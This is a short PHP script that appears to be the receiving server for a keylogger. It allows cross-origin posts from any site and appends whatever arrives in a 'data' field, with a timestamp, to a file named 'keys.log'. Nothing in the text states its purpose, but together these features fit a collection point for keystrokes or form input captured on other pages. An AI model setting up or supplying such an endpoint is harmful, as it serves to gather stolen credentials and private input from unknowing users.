<?php
header('Access-Control-Allow-Origin: *');
if(isset($_POST['data'])) {
    $timestamp = date('Y-m-d H:i:s');
    $data = $_POST['data'];
    file_put_contents('keys.log', "[$timestamp] $data\n", FILE_APPEND | LOCK_EX);
    echo 'OK';
}
?>